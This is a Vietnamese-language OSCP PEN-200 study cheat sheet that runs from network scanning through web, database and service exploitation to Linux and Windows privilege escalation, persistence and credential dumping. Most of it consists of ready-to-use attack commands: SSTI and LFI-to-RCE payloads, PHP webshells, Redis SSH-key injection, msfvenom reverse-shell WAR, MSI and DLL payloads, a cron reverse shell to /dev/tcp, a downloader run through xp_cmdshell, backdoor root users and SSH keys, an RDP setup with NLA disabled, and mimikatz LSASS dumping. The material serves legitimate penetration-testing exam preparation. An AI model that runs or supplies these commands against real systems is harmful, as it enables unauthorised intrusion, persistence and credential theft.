# OSCP PEN-200 — Ghi Chú Tiếng Việt (Có Dấu)

> **Tài nguyên Notion:**
> - [OSCP 2026 Resource](https://app.notion.com/p/OSCP-2026-Resource-38ffc7553bcc801f8c3cd93231135ebc)
> - [Flow 2026 OSCP](https://app.notion.com/p/Flow-2026-OSCP-3aefc7553bcc80b2b828d6b5d6edfd1b)
> - [PEN-200 IP/MAC 2026 — Ligolo module port forwarding](https://app.notion.com/p/PEN-200-IPMAC-2026-351fc7553bcc802dbf7fd6f62274ee99)

---

## 1. KHÁM PHÁ HOST & NMAP

### Tại sao phải scan nhiều bước?

Scan tất cả 65535 port trước để không bỏ sót service ẩn, sau đó mới detect version và chạy script. Nếu làm ngược lại (scan version ngay) sẽ rất chậm vì phải chờ timeout cho 65000 port không mở.

```bash
# BƯỚC 1: Tìm tất cả port đang mở — nhanh, không detect version
# --min-rate 5000 = gửi tối thiểu 5000 gói/giây (tăng tốc độ scan)
# -Pn = bỏ qua bước ping (mặc định nmap ping trước, nhiều máy block ICMP)
# -oN ports.txt = lưu kết quả ra file để dùng bước sau
nmap -p- --min-rate 5000 -Pn IP -oN ports.txt

# BƯỚC 2: Chỉ detect version + chạy script trên port đã mở
# Lấy danh sách port từ file, ghép thành chuỗi "22,80,443"
ports=$(grep "^[0-9]" ports.txt | cut -d'/' -f1 | tr '\n' ',')
# -sV = detect phiên bản service (Apache 2.4.41, OpenSSH 8.2...)
# -sC = chạy default scripts (tương đương --script=default)
nmap -sV -sC -p $ports IP -oN detail.txt

# BƯỚC 3: UDP — hay bị bỏ sót vì mặc định nmap chỉ scan TCP
# SNMP (161) = thông tin hệ thống, community string
# NFS (2049) = chia sẻ file, hay mount được không cần auth
# TFTP (69) = file server không cần xác thực
nmap -sU --top-ports 20 IP
```

### Ping sweep — tìm host đang sống trong subnet

```bash
# Linux — chạy song song 254 tiến trình, nhanh hơn nmap nhiều lần
# & = background, wait = chờ tất cả xong
for i in $(seq 1 254); do
    (ping -c1 -W1 192.168.100.$i &>/dev/null && echo "UP: 192.168.100.$i") &
done; wait

# Dùng biến SUBNET để linh hoạt khi pivot sang vùng khác
SUBNET=172.16.1
for i in $(seq 1 254); do
    (ping -c1 -W1 ${SUBNET}.$i &>/dev/null && echo "UP: ${SUBNET}.$i") &
done; wait

# fping — công cụ chuyên dụng, nhanh nhất
fping -a -g 192.168.100.0/24 2>/dev/null   # -a = chỉ hiện alive, -g = generate range

# nmap ping sweep — chậm hơn fping nhưng qua được firewall hơn
nmap -sn 192.168.100.0/24 --open

# PowerShell (khi đang ở Windows target)
1..254 | ForEach-Object {
    $ip = "192.168.1.$_"
    if (Test-Connection -Count 1 -Quiet $ip -ErrorAction SilentlyContinue) {
        Write-Host "UP: $ip"
    }
}
```

### Scan qua tunnel (Proxychains)

```bash
# Lý do phải dùng -sT thay -sS:
# -sS (SYN scan) = gửi raw packet, cần quyền root VÀ không qua được SOCKS proxy
# -sT (TCP connect) = dùng connect() bình thường, qua được SOCKS proxy
# -Pn = bắt buộc vì ping không qua được SOCKS

proxychains nmap -sT -Pn --open -p 22,80,443,445,3389,8080 192.168.1.0/24
```

### Port Knocking — mở cổng ẩn

**Port Knocking là gì?** Dịch vụ (thường là SSH) bị ẩn hoàn toàn sau firewall. Chỉ mở sau khi gửi SYN đúng thứ tự đến các port được cấu hình. Dấu hiệu: SSH không thấy trên nmap dù có hint từ file `/etc/knockd.conf` hoặc source code.

```bash
# Đọc cấu hình để biết sequence (thứ tự) và timeout
cat /etc/knockd.conf
# → sequence = 7000,8000,9000   (gõ đúng thứ tự này)
# → seq_timeout = 10            (phải hoàn thành trong 10 giây)

# Cách 1: Dùng tool knock (đơn giản nhất)
knock 192.168.111.3 7000 8000 9000

# Cách 2: Dùng nmap — --max-retries 0 = chỉ gửi 1 SYN, không chờ, không retry
nmap -Pn --max-retries 0 -p 7000 192.168.111.3
nmap -Pn --max-retries 0 -p 8000 192.168.111.3
nmap -Pn --max-retries 0 -p 9000 192.168.111.3

# Cách 3: nc (netcat) — backup khi không có knock
for p in 7000 8000 9000; do nc -z -w1 192.168.111.3 $p; done

# Verify sau khi knock — SSH đã mở chưa?
nmap -Pn -p 22 192.168.111.3

# Tìm sequence trong git history (nếu có .git exposure)
git log -p --all | grep -i "knock\|sequence"
```

---

## 2. BẢNG PORT NHANH — THỬ NGAY KHI THẤY

| Port | Dịch vụ | Việc đầu tiên cần làm |
|------|---------|----------------------|
| 21 | FTP | Thử `anonymous` login không cần pass |
| 22 | SSH | Thử creds tìm được, default creds |
| 25 | SMTP | Enum users, test relay |
| 53 | DNS | Zone transfer: `dig axfr @IP domain` |
| 80/443 | HTTP/HTTPS | gobuster, nikto, kiểm tra source |
| 139/445 | SMB | Null session, list shares, enum |
| 389/636 | LDAP | Enum users, attributes |
| 1433 | MSSQL | xp_cmdshell RCE |
| 3306 | MySQL | Thử root không pass, read/write file |
| 3389 | RDP | Thử creds, BlueKeep nếu cũ |
| 5985/5986 | WinRM | evil-winrm nếu có creds |
| 6379 | Redis | Không auth → RCE qua SSH keys |
| 8080 | Tomcat | Deploy WAR shell |
| 2049 | NFS | Mount share về Kali |
| 27017 | MongoDB | Thường không cần auth → dump DB |

---

## 3. FTP (21) & SSH (22)

### FTP

```bash
# Anonymous login — luôn thử trước khi làm gì khác
ftp IP
# Username: anonymous
# Password: (nhấn Enter để trống)

ftp -A IP   # force anonymous mode

# Các lệnh trong FTP sau khi đăng nhập:
binary      # QUAN TRỌNG: chuyển sang binary mode trước khi transfer file nhị phân
            # Nếu không có lệnh này, file exe/zip sẽ bị corrupt khi download
get file.txt       # download 1 file
mget *             # download tất cả file trong thư mục hiện tại
put shell.php      # upload file lên (nếu có quyền ghi)
ls -la             # hiện cả file ẩn (bắt đầu bằng dấu chấm)
cd ..              # di chuyển thư mục

# Brute force FTP khi biết username
hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://IP
```

### SSH

```bash
# Kết nối cơ bản
ssh user@IP
ssh -i id_rsa user@IP   # dùng SSH private key
                        # LƯU Ý: phải chmod 600 id_rsa trước không SSH sẽ từ chối!
chmod 600 id_rsa && ssh -i id_rsa user@IP

ssh -o StrictHostKeyChecking=no user@IP   # bỏ qua kiểm tra host key (tiết kiệm thời gian)

# rbash escape — khi vào được nhưng bị giới hạn shell
# Dấu hiệu: "-rbash: command not found", "command not allowed"
ssh user@IP -t "bash --noprofile"   # yêu cầu server chạy bash không load profile
ssh user@IP -t "/bin/bash"
ssh user@IP -t "/bin/sh"

# Sau khi escape rbash, fix PATH bị thiếu:
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

---

## 4. TẤN CÔNG WEB

### Enumeration (Liệt kê)

```bash
# gobuster — dò thư mục và file ẩn trên web server
# -x = extension cần thêm vào mỗi từ trong wordlist
# -t 40 = 40 luồng song song (tăng tốc)
gobuster dir -u http://IP \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt \
  -x php,html,txt,bak,zip,old -t 40

# ffuf — linh hoạt hơn gobuster, hỗ trợ filter theo size/status
# -ac = tự động calibrate (loại bỏ response "rác" dựa trên kích thước)
ffuf -u http://IP/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -ac -e .php,.bak,.zip,.old,.conf -t 40

# nikto — scan lỗ hổng phổ biến + misconfiguration
nikto -h http://IP -C all

# whatweb — nhận diện framework, CMS, phiên bản
whatweb http://IP
```

### VHOST / Subdomain

```bash
# Lấy kích thước response mặc định để filter ra false positives
curl -s http://IP/ | wc -c

# ffuf fuzz Host header — tìm virtual host ẩn
# -fs SIZE = filter out response có size = SIZE (loại false positive)
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://IP -H "Host: FUZZ.target.htb" -fs SIZE -t 40

# Thêm vào /etc/hosts để truy cập
echo "IP subdomain.target.htb" >> /etc/hosts
```

### Git / Backup Exposure — Nguồn creds phổ biến nhất

**Tại sao nguy hiểm?** Developer đẩy code lên web server nhưng quên không xóa thư mục `.git`. Từ đây có thể download toàn bộ source code VÀ lịch sử commit — bao gồm cả những credentials đã bị xóa.

```bash
# Bước 1: Xác nhận .git có bị lộ không
curl -s http://IP/.git/HEAD
# Nếu trả về "ref: refs/heads/main" → CÓ! Dump được toàn bộ

# Bước 2: Dump toàn bộ source code về local
git-dumper http://IP/.git/ /tmp/git_dump/
# git-dumper sẽ tự reconstruct thư mục .git từ các file rời rạc

# Bước 3: Xem lịch sử commit
cd /tmp/git_dump/
git log --oneline                  # danh sách commit ngắn gọn — đọc hết
git log --all --oneline            # bao gồm tất cả branch (kể cả branch ẩn)
git log --oneline --graph --all    # hiện cây branch dạng đồ thị

# Bước 4: Xem nội dung từng commit đáng nghi
# Dòng bắt đầu bằng "+" = dòng được THÊM vào
# Dòng bắt đầu bằng "-" = dòng bị XÓA ← đây là chỗ creds bị xóa!
git show a3f9b2c
# → -DB_PASSWORD=SuperSecret2024!   dòng bị xóa = CREDS ĐÃ BỊ XÓA NHƯNG VẪN CÒN TRONG HISTORY!

# So sánh 2 commit gần nhất
git diff HEAD~1 HEAD

# Bước 5: Tự động tìm credentials trong toàn bộ history
# "^-" = pattern khớp dòng bắt đầu bằng "-" (dòng bị xóa trong diff)
git log -p --all | grep "^-" | grep -i "pass\|key\|secret\|token\|api"

# Bước 6: Tìm file bị xóa hoàn toàn (xóa cả file, không chỉ nội dung)
git log --all --diff-filter=D --summary | grep "delete"
git show COMMIT_HASH:path/to/deleted/file   # đọc nội dung file đã bị xóa

# Bước 7: Checkout commit cũ để xem trạng thái cũ của code
git stash && git checkout a3f9b2c
ls -la && cat config/database.php
git checkout main   # quay lại sau khi xem xong

# Bước 8: Grep source code hiện tại
grep -ri "password\|secret\|key\|token" /tmp/git_dump/ | grep -v ".git"

# Các file backup hay bị quên trên web server
curl -s http://IP/.env              # biến môi trường: DB_PASS, APP_KEY, AWS_SECRET
curl -s http://IP/wp-config.php.bak # WordPress config backup
curl -s http://IP/.htpasswd         # Apache basic auth credentials
gobuster dir -u http://IP \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,php.bak,bak,old,zip,tar.gz,conf,sql,log -t 40
```

### SQL Injection

```bash
# sqlmap — tự động khai thác SQLi
# --dbs = liệt kê tất cả database
sqlmap -u "http://IP/page?id=1" --dbs

# Dump dữ liệu từ database và bảng cụ thể
sqlmap -u "http://IP/page?id=1" -D dbname --tables         # liệt kê bảng
sqlmap -u "http://IP/page?id=1" -D dbname -T users --dump  # dump bảng users

# POST request (form đăng nhập)
sqlmap -u "http://IP/login" --data="user=admin&pass=test" --dbs

# Dùng Burp request đã lưu (-r) — chính xác nhất, giữ nguyên header/cookie
sqlmap -r request.txt --level=5 --risk=3 --dbs
# --level 5 = test nhiều điểm injection hơn
# --risk 3 = thử cả payload có thể gây hại (UPDATE, DELETE)
```

### LFI (Local File Inclusion) → RCE

**LFI là gì?** Web app đọc file dựa trên input của user mà không validate. Có thể đọc `/etc/passwd`, file cấu hình, SSH key, và nâng cao hơn là thực thi code.

```bash
# LFI cơ bản — đọc /etc/passwd
curl "http://IP/page?file=../../../../etc/passwd"

# Bypass filter "../" — web app có thể filter dấu "../" nhưng không filter "..../"
curl "http://IP/page?file=....//....//etc/passwd"

# PHP wrapper — đọc source code PHP (trả về base64, không thực thi)
# Hữu ích khi muốn đọc nội dung file PHP mà không để server thực thi
curl "http://IP/?page=php://filter/convert.base64-encode/resource=index.php"
# Decode: echo "BASE64" | base64 -d

# PHP data wrapper — thực thi PHP code trực tiếp qua URL
curl "http://IP/?page=data://text/plain,<?php system('id');?>"

# Log Poisoning → RCE:
# Bước 1: Inject PHP code vào User-Agent header → lưu vào access log
curl "http://IP/" -H "User-Agent: <?php system(\$_GET['cmd']); ?>"
# Bước 2: Trigger qua LFI — lúc này access log chứa PHP code, server sẽ thực thi
curl "http://IP/?file=/var/log/apache2/access.log&cmd=id"
```

### File Upload Bypass

```bash
# Extension thay thế — web chỉ block .php nhưng không block .phtml
mv shell.php shell.phtml      # PHP thực thi cả .phtml, .php5, .phar, .php7

# Magic bytes bypass — web kiểm tra vài byte đầu file (file signature)
# GIF89a là magic bytes của file GIF → server nghĩ đây là ảnh
printf "GIF89a" > shell.php.gif && cat shell.php >> shell.php.gif

# Tạo web shell cơ bản
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Qua Burp: Đổi Content-Type header từ "application/x-php" sang "image/jpeg"
# để bypass MIME type check phía server
```

### SSTI (Server-Side Template Injection)

**SSTI là gì?** Template engine (Jinja2, Twig) xử lý input của user như là template code. Nếu gửi `{{7*7}}` và server trả về `49` → có SSTI → RCE.

```bash
# Test payload — gửi vào các input field, URL param, header
# {{7*7}} → 49 = Jinja2 (Python/Flask) hoặc Twig (PHP)
# ${7*7} → 49 = FreeMarker (Java)
# <%= 7*7 %> → 49 = ERB (Ruby)

# Jinja2 (Flask) RCE — đọc output của lệnh OS
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{lipsum.__globals__.os.popen('id').read()}}

# Twig (PHP) RCE
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# FreeMarker (Java) RCE
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# Dùng tool tplmap để tự động detect và exploit
python3 tplmap.py -u "http://IP/page?name=test" --os-shell
```

### XXE (XML External Entity)

**XXE là gì?** Server xử lý XML input và cho phép khai báo external entity. Có thể đọc file hệ thống hoặc thực hiện SSRF.

```xml
<!-- Inject vào XML request body (qua Burp) -->
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>

<!-- Đọc file PHP source (wrap trong base64 để không bị parse lỗi) -->
<!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">]>
```

### SSRF (Server-Side Request Forgery)

**SSRF là gì?** Server gửi HTTP request theo URL của user. Có thể dùng để scan nội bộ, truy cập metadata AWS, hoặc bypass authentication.

```bash
# Test: gửi request về Kali để confirm SSRF
nc -lvnp 80   # lắng nghe trên Kali
# Payload: ?url=http://KALI_IP/test → nếu nhận được request → SSRF xác nhận

# Scan port nội bộ (server sẽ scan thay cho mình)
?url=http://127.0.0.1:3306   # MySQL internal port
?url=http://127.0.0.1:8080   # Jenkins, Tomcat...

# AWS metadata — lấy IAM credentials
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Bypass IP filter — khi server chặn 127.0.0.1
?url=http://0177.0.0.1/      # octal notation
?url=http://2130706433/      # decimal notation của 127.0.0.1
?url=http://127.0.0.1.nip.io/ # DNS-based bypass
```

---

## 5. CƠ SỞ DỮ LIỆU

### MSSQL (1433)

```bash
# Kết nối từ Kali
impacket-mssqlclient USER:PASS@IP

# Trong MSSQL shell:
# enable_xp_cmdshell → bật khả năng chạy lệnh OS
# xp_cmdshell "lệnh" → thực thi lệnh hệ điều hành với quyền của SQL Server
SQL> enable_xp_cmdshell
SQL> xp_cmdshell "whoami"
SQL> xp_cmdshell "powershell -c iwr http://KALI/nc.exe -OutFile C:\temp\nc.exe"

# Từ Kali không cần shell tương tác
netexec mssql IP -u USER -p PASS -q "SELECT @@version"   # -q = SQL query
netexec mssql IP -u USER -p PASS -x "whoami"              # -x = OS command
```

### MySQL (3306)

```bash
# Kết nối — -p'' = blank password (thử root không cần pass)
mysql -u root -p'' -h IP

# Các lệnh trong MySQL:
# SHOW DATABASES;           → liệt kê tất cả database
# USE tên_db;               → chuyển sang database
# SHOW TABLES;              → liệt kê bảng
# SELECT * FROM users;      → dump bảng

# Đọc file hệ thống (cần FILE privilege)
# SELECT LOAD_FILE('/etc/passwd');

# Ghi web shell vào thư mục web (cần quyền ghi)
# SELECT '<?php system($_GET["cmd"]);?>' INTO OUTFILE '/var/www/html/shell.php';
```

### Redis (6379)

**Redis là gì?** Database in-memory, thường không cần authentication. Có thể abuse để ghi SSH key vào authorized_keys của root.

```bash
# Kiểm tra kết nối
redis-cli -h IP ping    # → PONG = kết nối thành công
redis-cli -h IP keys '*'  # liệt kê tất cả key

# RCE qua SSH keys — cần quyền ghi vào /root/.ssh/
# Bước 1: Tạo SSH key pair trên Kali
ssh-keygen -t rsa -f /tmp/redis_key -N ''   # -N '' = không có passphrase

# Bước 2: Cấu hình Redis lưu vào thư mục SSH của root
redis-cli -h IP config set dir /root/.ssh/            # đặt thư mục lưu
redis-cli -h IP config set dbfilename authorized_keys # tên file = authorized_keys

# Bước 3: Ghi public key vào Redis (thêm newline để không bị lẫn với data Redis)
redis-cli -h IP set crack "\n\n$(cat /tmp/redis_key.pub)\n\n"

# Bước 4: Lưu xuống disk
redis-cli -h IP save

# Bước 5: SSH vào bằng key vừa ghi
ssh -i /tmp/redis_key root@IP
```

---

## 6. DỊCH VỤ MẠNG

### SMB (445)

```bash
# Null session — liệt kê shares không cần credentials
netexec smb IP -u '' -p '' --shares     # -u '' -p '' = không có creds
smbclient -L //IP/ -N                   # -N = no password
smbmap -H IP -u '' -p ''               # hiển thị quyền trên từng share

# Với credentials đã có
netexec smb IP -u USER -p PASS --shares
netexec smb IP -u USER -p PASS --sam           # dump SAM database (cần admin)
netexec smb IP -u USER -p PASS -x "whoami"    # thực thi lệnh OS

# Kết nối và duyệt share
smbclient //IP/ShareName -N

# Download TẤT CẢ file trong share về local — rất hữu ích
smbclient //IP/Share -N -c 'recurse ON; mget *'
# recurse ON = đệ quy vào subdirectory
# mget * = download tất cả
```

### Responder + NTLM Relay

**Cơ chế:** Khi máy Windows tìm kiếm resource trên mạng (share, printer) và không tìm thấy qua DNS → broadcast LLMNR/NBT-NS → Responder trả lời giả → Windows gửi NTLM authentication đến Responder.

```bash
# Bước 1: Tìm máy không có SMB Signing (relay target)
# SMB Signing = bảo vệ chống relay, nếu OFF → relay được
netexec smb 192.168.1.0/24 --gen-relay-list relay_targets.txt
# Machines với "signing: False" có thể bị relay

# Chế độ 2a: Chỉ BẮT HASH (không relay) → crack offline
sudo responder -I tun0 -wrf
# -w = WPAD server, -r = redirect, -f = fingerprint
# Kết quả lưu tại /usr/share/responder/logs/
hashcat -m 5600 ntlmv2.txt rockyou.txt   # crack NTLMv2

# Chế độ 2b: RELAY hash → tắt SMB/HTTP để không conflict với ntlmrelayx
sed -i 's/SMB = On/SMB = Off/' /etc/responder/Responder.conf
sed -i 's/HTTP = On/HTTP = Off/' /etc/responder/Responder.conf

# Terminal 1 — relay tool, tự động dump SAM khi relay thành công
impacket-ntlmrelayx -tf relay_targets.txt -smb2support

# Terminal 2 — bắt request và chuyển cho ntlmrelayx
sudo responder -I tun0
```

### NFS (2049)

```bash
# Liệt kê shares NFS
showmount -e IP

# Mount share về Kali
mkdir /mnt/nfs
mount -t nfs IP:/share /mnt/nfs -o nolock   # -o nolock = không dùng file locking
ls -la /mnt/nfs

# Nếu share yêu cầu UID cụ thể
# Tạo user với UID khớp để có quyền đọc
useradd -u 1001 fakeu && su fakeu
```

### Tomcat (8080)

```bash
# Default credentials: admin:admin, tomcat:tomcat, tomcat:s3cret
# Tạo WAR shell (Java Web Archive) chứa JSP shell
msfvenom -p java/jsp_shell_reverse_tcp LHOST=KALI LPORT=4444 -f war -o shell.war

# Deploy lên Tomcat Manager (/manager/text/ = API endpoint, /manager/html/ = UI)
curl http://IP:8080/manager/text/deploy?path=/shell -u tomcat:s3cret -T shell.war

# Trigger shell — truy cập path vừa deploy
curl http://IP:8080/shell/
```

---

## 7. LEO THANG ĐẶC QUYỀN LINUX

### Thứ tự kiểm tra (theo độ nhanh)

```bash
# 1. Thông tin cơ bản — LUÔN chạy đầu tiên
id            # user hiện tại, group membership
sudo -l       # QUAN TRỌNG NHẤT: lệnh nào được sudo mà không cần pass?
uname -a      # kernel version → tìm kernel exploit
whoami && hostname && ip a   # thông tin tổng quan

# 2. SUID — file chạy với quyền của OWNER (thường là root)
# Lý do nguy hiểm: nếu có lỗ hổng trong file SUID → leo thang được
find / -perm -4000 2>/dev/null   # -perm -4000 = có bit SUID
find / -perm -2000 2>/dev/null   # SGID (tương tự nhưng chạy với group)

# 3. Capabilities — ít người kiểm tra nhưng HAY gặp trong OSCP!
getcap -r / 2>/dev/null
# Ví dụ nguy hiểm:
# python3 = cap_setuid → python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
# perl = cap_setuid → perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/bash"'

# 4. Cron jobs — script chạy định kỳ, nếu script writable → RCE với quyền cao hơn
crontab -l                              # cron của user hiện tại
cat /etc/crontab                        # cron toàn hệ thống
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/   # cron files

# 5. Credentials trong env vars và proc
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i "pass\|key\|token\|secret"

# 6. LinPEAS — tự động scan tất cả
wget http://KALI/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh | tee /tmp/lpe.txt
```

### Sudo Abuse — tra GTFObins

**GTFObins** (https://gtfobins.github.io/) là database các binary Unix có thể leo thang đặc quyền khi có SUID hoặc sudo.

```bash
sudo vim -c ':!/bin/bash'            # vim: execute shell command
sudo find / -exec bash -i \;         # find: execute command với -exec
sudo python3 -c 'import os; os.system("/bin/bash")'   # python
sudo perl -e 'exec "/bin/bash"'      # perl
sudo awk 'BEGIN {system("/bin/bash")}' # awk
sudo less /etc/passwd                # less: gõ !bash sau khi mở
sudo nano /etc/passwd                # nano: Ctrl+R → Ctrl+X → bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash
```

### Writable /etc/passwd

```bash
# Nếu /etc/passwd writable → thêm user root mới (uid=0)
# Tạo password hash
openssl passwd -1 -salt salt password123   # → $1$salt$...

# Thêm user mới với uid=0 (root)
echo 'hacker:$1$salt$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker   # → root shell
```

### Cron Job Writable

```bash
# Tìm script được cron chạy mà mình có quyền ghi
# Kiểm tra quyền:
ls -la /path/to/cron/script.sh   # nếu writable → overwrite

# Overwrite bằng reverse shell
echo 'bash -i >& /dev/tcp/KALI/4444 0>&1' > /path/to/cron/script.sh
# Chờ cron chạy → nhận shell với quyền của user chạy cron (thường root)
```

### Restricted Shell Escape (rbash)

```bash
# Dấu hiệu: "-rbash: command not allowed", PATH bị giới hạn, không dùng được cd

# Cách 1: Python
python3 -c 'import os; os.system("/bin/bash")'
python -c 'import os; os.system("/bin/bash")'

# Cách 2: vi / vim
vi
# Trong vi: :!/bin/bash
# Hoặc: :set shell=/bin/bash → :shell

# Cách 3: nano
nano
# Ctrl+R → Ctrl+X → nhập "bash" → Enter

# Cách 4: SSH với tùy chọn bypass
ssh user@IP -t "bash --noprofile"   # --noprofile = không load .bash_profile (không có rbash)
ssh user@IP -t "/bin/bash"

# Sau khi escape — fix PATH bị thiếu command
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

---

## 8. LEO THANG ĐẶC QUYỀN WINDOWS

```powershell
# Thông tin cơ bản — LUÔN chạy đầu tiên
whoami /all        # user, group, VÀ privileges — đọc kỹ phần Privileges!
systeminfo         # OS version, hotfixes — tìm missing patch
wmic qfe list brief   # danh sách hotfix đã cài
cmdkey /list       # saved credentials — có thể dùng runas

# Tìm file chứa password
Get-ChildItem "C:\Users" -Recurse -Include *.txt,*.xml,*.ini 2>$null |
  Select-String "password" -CaseSensitive:$false

# PowerShell history — dev hay gõ nhầm creds vào đây!
type C:\Users\USER\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Registry search
reg query HKLM /f password /t REG_SZ /s   # tìm "password" trong toàn bộ HKLM
```

### SeImpersonatePrivilege — Rất phổ biến trong OSCP

**Tại sao phổ biến?** IIS web server, SQL Server, và nhiều service chạy dưới account có SeImpersonatePrivilege. Khi khai thác web shell → đây thường là quyền có sẵn.

```bash
whoami /priv | findstr "Impersonate"
# → SeImpersonatePrivilege = Enabled → GodPotato hoặc PrintSpoofer

# GodPotato — Windows Server 2012+ và Windows 10+
.\GodPotato.exe -cmd "nc.exe KALI 4444 -e cmd"

# PrintSpoofer — Windows 10 và Server 2016/2019
.\PrintSpoofer.exe -i -c cmd   # -i = interactive shell
```

### AlwaysInstallElevated

```bash
# Kiểm tra — CẢ HAI key phải = 1 thì mới khai thác được
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Tạo MSI payload (MSI chạy với quyền SYSTEM khi AlwaysInstallElevated = 1)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f msi -o shell.msi

# Chạy MSI trên target
msiexec /quiet /qn /i C:\temp\shell.msi
# /quiet = không hiện dialog, /qn = không có UI
```

### DLL Hijacking

**Cơ chế:** Windows tìm DLL theo thứ tự (thư mục EXE trước, System32 sau). Nếu ứng dụng cố load `TextShaping.dll` nhưng không tìm thấy trong thư mục của nó → tìm System32. Nếu mình có quyền ghi vào thư mục EXE → đặt DLL giả tên `TextShaping.dll` → Windows load DLL của mình.

```bash
# Phát hiện bằng Procmon (Sysinternals) trên target:
# Filter: Process Name = target.exe AND Result = NAME NOT FOUND AND Path ends with .dll
# → Tìm dòng "NAME NOT FOUND" trong thư mục mình có quyền ghi

# Kiểm tra quyền ghi
icacls "C:\Program Files\VulnApp\"
# Tìm: (W) hoặc (F) cho Users/Everyone/Authenticated Users

# Tạo DLL payload (tên PHẢI khớp chính xác với tên Procmon chỉ ra)
# Từ Kali:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f dll -o TextShaping.dll

# Hoặc tự compile — thêm user admin:
x86_64-w64-mingw32-gcc -shared -o TextShaping.dll dll_backdoor.c -lws2_32

# Copy DLL vào thư mục EXE, restart service
sc stop "ServiceName" && sc start "ServiceName"
```

---

## 9. PERSISTENCE — SAU KHI LEO THANG

### Linux — Sau khi có root

```bash
# Thêm user mới vào group sudo/wheel
useradd -m -s /bin/bash hacker          # tạo user có home dir và bash shell
echo "hacker:Password123!" | chpasswd   # đặt password
usermod -aG sudo hacker                 # group sudo (Ubuntu/Debian)
usermod -aG wheel hacker                # group wheel (CentOS/RHEL)

# NOPASSWD sudo — không cần nhập password khi sudo
echo "hacker ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers

# Bật SSH daemon
systemctl enable ssh && systemctl start ssh

# Cho phép SSH qua firewall
ufw allow 22/tcp                        # Ubuntu UFW
firewall-cmd --permanent --add-service=ssh && firewall-cmd --reload   # firewalld

# Sửa cấu hình SSH nếu cần
sed -i 's/#PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config
sed -i 's/PasswordAuthentication no/PasswordAuthentication yes/' /etc/ssh/sshd_config
systemctl restart ssh

# SSH key backdoor — không cần password, khó detect hơn
mkdir -p /home/hacker/.ssh && chmod 700 /home/hacker/.ssh
echo "ssh-rsa AAAA...KEY_CỦA_KALI..." >> /home/hacker/.ssh/authorized_keys
chmod 600 /home/hacker/.ssh/authorized_keys
chown -R hacker:hacker /home/hacker/.ssh

# Thêm key vào root luôn cho chắc
mkdir -p /root/.ssh
echo "ssh-rsa AAAA...KEY_CỦA_KALI..." >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

# Kết nối từ Kali
ssh hacker@IP             # bằng password
ssh -i id_rsa hacker@IP   # bằng key (không cần password)
```

### Windows — Sau khi có Administrator/SYSTEM

```powershell
# Thêm user mới
net user hacker Password123! /add
net localgroup administrators hacker /add
net localgroup "Remote Desktop Users" hacker /add   # cho phép RDP

# Bật RDP (3389)
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
# Tắt NLA nếu muốn kết nối không cần Kerberos
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v UserAuthentication /t REG_DWORD /d 0 /f
# Mở firewall
netsh advfirewall firewall add rule name="RDP" protocol=TCP dir=in localport=3389 action=allow

# Kết nối RDP từ Kali
xfreerdp /u:hacker /p:Password123! /v:IP /dynamic-resolution +clipboard
rdesktop IP -u hacker -p Password123!

# Bật WinRM (5985) — dùng evil-winrm từ Kali
Enable-PSRemoting -Force
# Nếu báo lỗi "network connection type must be Private":
Set-NetConnectionProfile -InterfaceAlias (Get-NetAdapter | Select -First 1).Name -NetworkCategory Private
Enable-PSRemoting -Force -SkipNetworkProfileCheck   # skip kiểm tra network profile
netsh advfirewall firewall add rule name="WinRM" protocol=TCP dir=in localport=5985 action=allow

# Kết nối từ Kali
evil-winrm -i IP -u hacker -p Password123!

# Bật SSH trên Windows Server 2019+ / Windows 10+
Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
netsh advfirewall firewall add rule name="SSH" protocol=TCP dir=in localport=22 action=allow

# Verify
net user hacker          # kiểm tra user + group
qwinsta                  # xem ai đang RDP session
```

---

## 10. DUMP CREDENTIALS

```bash
# Từ Kali — không cần file trên target
impacket-secretsdump USER:PASS@IP              # dump SAM, LSA secrets
impacket-secretsdump -hashes :NTLM_HASH USER@IP   # Pass-the-Hash

# Mimikatz — đọc plaintext password từ LSASS memory
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
# privilege::debug = cần để đọc LSASS
# sekurlsa::logonpasswords = dump tất cả creds trong LSASS

